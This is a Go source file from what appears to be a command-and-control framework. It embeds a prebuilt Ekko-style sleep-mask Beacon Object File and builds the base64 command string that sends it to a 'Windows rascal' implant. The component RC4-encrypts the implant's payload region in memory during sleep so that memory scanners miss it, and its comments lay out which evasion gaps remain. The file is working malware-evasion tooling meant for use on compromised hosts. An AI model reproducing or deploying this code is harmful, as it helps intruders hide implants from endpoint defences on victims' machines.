// Package sleepmaskbof ships the prebuilt ADV-1 sleep-mask BOF and the helper to
// dispatch it to a peer. The object is compiled from bof-src/sleepmask/ (see that
// directory's build.sh) and embedded here so the controller can hand a Windows
// rascal an Ekko-style region masker that runs entirely in memory — no object
// touches the target disk.
//
// The BOF flips a caller-supplied region RW, RC4-encrypts it in place (the
// classic Ekko cipher ADVAPI32$SystemFunction032), sleeps, decrypts, and restores
// RX — the whole cycle on a timer-queue worker thread while the calling thread is
// parked on an event, so during the sleep no thread executes inside the region
// and its bytes are ciphertext.
//
// HONEST SCOPE (mirrored in RestGaps and the command help): the BOF masks ONLY
// the region it is pointed at (the beacon/loader's own allocated payload region),
// or — in the default self-test mode — a region it allocates itself. It does NOT
// mask the host process's other memory. For a pure-Go implant the Go runtime
// image, goroutine stacks and heap stay RX-mapped and are untouched — a pure-Go
// implant cannot self-encrypt from within its own live runtime. The full Ekko
// RtlCaptureContext/NtContinue ROP chain that also masks the calling thread's
// stack is a documented rest-gap; this is the timer-queue region-mask core.
//
// Windows-x64 only: the timer-queue + VirtualProtect + SystemFunction032 ABI has
// no portable equivalent. Object() returns an error on any other target.
package sleepmaskbof

import (
	"embed"
	"encoding/base64"
	"fmt"

	"internal/sync-mesh/pkg/bof"
)

//go:embed objs/sleepmask.coff.x64.o
var objFS embed.FS

// Object returns the embedded BOF object for the given target OS/arch. The
// sleep-mask is Windows-x64 only; every other target is an explicit, honest
// error rather than a silent no-op.
func Object(os, arch string) ([]byte, error) {
	switch os {
	case "windows", "win":
		switch arch {
		case "", "x64", "amd64", "x86_64":
			data, err := objFS.ReadFile("objs/sleepmask.coff.x64.o")
			if err != nil {
				return nil, fmt.Errorf("sleepmaskbof: embedded object missing: %w", err)
			}
			return data, nil
		default:
			return nil, fmt.Errorf("sleepmaskbof: unsupported arch %q (Windows x64 only)", arch)
		}
	default:
		return nil, fmt.Errorf("sleepmaskbof: unsupported OS %q — the sleep-mask is a Windows x64 BOF (timer-queue + VirtualProtect + SystemFunction032); no equivalent on this target", os)
	}
}

// BuildPayload returns the full `bof <base64_obj> go <base64_args>` command
// string to send to a Windows rascal.
//
// base is the region to mask, formatted as a hex string ("0x..." or bare hex);
// pass "" to run the self-verifying test mode (the BOF allocates and masks its
// OWN region and proves the primitive round-trips). size is the region length in
// bytes (0 => self-test default of 4096). sleepMs is the mask/sleep duration
// (<=0 => 1000ms). Args are packed in the loader's Beacon format in the order the
// BOF's go() reads them: sleepMs(int), size(int), base(string).
func BuildPayload(os, arch, base string, size, sleepMs int) (string, error) {
	obj, err := Object(os, arch)
	if err != nil {
		return "", err
	}
	if sleepMs <= 0 {
		sleepMs = 1000
	}
	if size < 0 {
		size = 0
	}
	args := bof.PackArgs(int32(sleepMs), int32(size), base)
	return "bof " + base64.StdEncoding.EncodeToString(obj) + " go " +
		base64.StdEncoding.EncodeToString(args), nil
}
